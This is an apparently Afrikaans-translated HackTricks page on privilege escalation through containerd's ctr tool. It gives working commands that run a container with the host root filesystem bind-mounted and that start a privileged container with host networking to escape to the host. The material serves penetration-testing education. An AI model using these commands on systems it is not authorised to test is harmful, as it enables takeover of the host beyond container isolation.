# <span class="translation-source-anchor" id="containerd-ctr-privilege-escalation"></span>Containerd (ctr)-voorregte-eskalasie

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>Basiese inligting

Gaan na die volgende skakel om te leer **waar `containerd` en `ctr` in die houerstapel inpas**:

{{#ref}}
container-security/runtimes-and-engines.md
{{#endref}}

## PE 1

As jy vind dat ’n gasheer die `ctr`-opdrag bevat, die oorspronklike CLI wat saam met containerd gebundel is:<sup>[[1]](#references)</sup>

```bash
which ctr
/usr/bin/ctr
```

Jy kan die beelde lys wat aan containerd bekend is:<sup>[[2]](#references)</sup>

```bash
ctr image list
REF                                  TYPE                                                 DIGEST                                                                  SIZE      PLATFORMS   LABELS
registry:5000/alpine:latest application/vnd.docker.distribution.manifest.v2+json sha256:0565dfc4f13e1df6a2ba35e8ad549b7cb8ce6bccbc472ba69e3fe9326f186fe2 100.1 MiB linux/amd64 -
registry:5000/ubuntu:latest application/vnd.docker.distribution.manifest.v2+json sha256:ea80198bccd78360e4a36eb43f386134b837455dc5ad03236d97133f3ed3571a 302.8 MiB linux/amd64 -
```

Begin dan **een van dié beelde met die gasheer se wortelgids rekursief by die houer se wortelgids gebindemonteer**:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
ctr run --mount type=bind,src=/,dst=/,options=rbind -t registry:5000/ubuntu:latest ubuntu bash
```

## PE 2

Begin ’n houer in bevoorregte modus en toets of jy daaruit kan ontsnap.\
Jy kan ’n bevoorregte houer met gasheernetwerkwerk gebruik as:<sup>[[5]](#references)[[6]](#references)</sup>

```bash
 ctr run --privileged --net-host -t registry:5000/modified-ubuntu:latest ubuntu bash
```

`--privileged` gee die proses die oproeper se effektiewe Linux-vermoëns en verwyder verskeie isolasiekontroles, maar ontsnapping bly omgewingsafhanklik; gebruik die tegnieke op die volgende bladsy om daarvoor te toets:<sup>[[5]](#references)</sup>

{{#ref}}
container-security/
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Aan die gang met containerd](https://github.com/containerd/containerd/blob/main/docs/getting-started.md)
- [2] [Implementering van die ctr image-opdrag](https://github.com/containerd/containerd/blob/main/cmd/ctr/commands/images/images.go)
- [3] [Implementering van die ctr run-opdrag](https://github.com/containerd/containerd/blob/main/cmd/ctr/commands/run/run.go)
- [4] [Dokumentasie oor Linux-kern se gedeelde subbome](https://docs.kernel.org/filesystems/sharedsubtree.html)
- [5] [containerd OCI-pakket: `WithPrivileged`](https://pkg.go.dev/github.com/containerd/containerd%40v1.7.33/oci)
- [6] [containerd `ctr`-opdragvlae](https://github.com/containerd/containerd/blob/main/cmd/ctr/commands/commands.go)

{{#include ../../banners/hacktricks-training.md}}
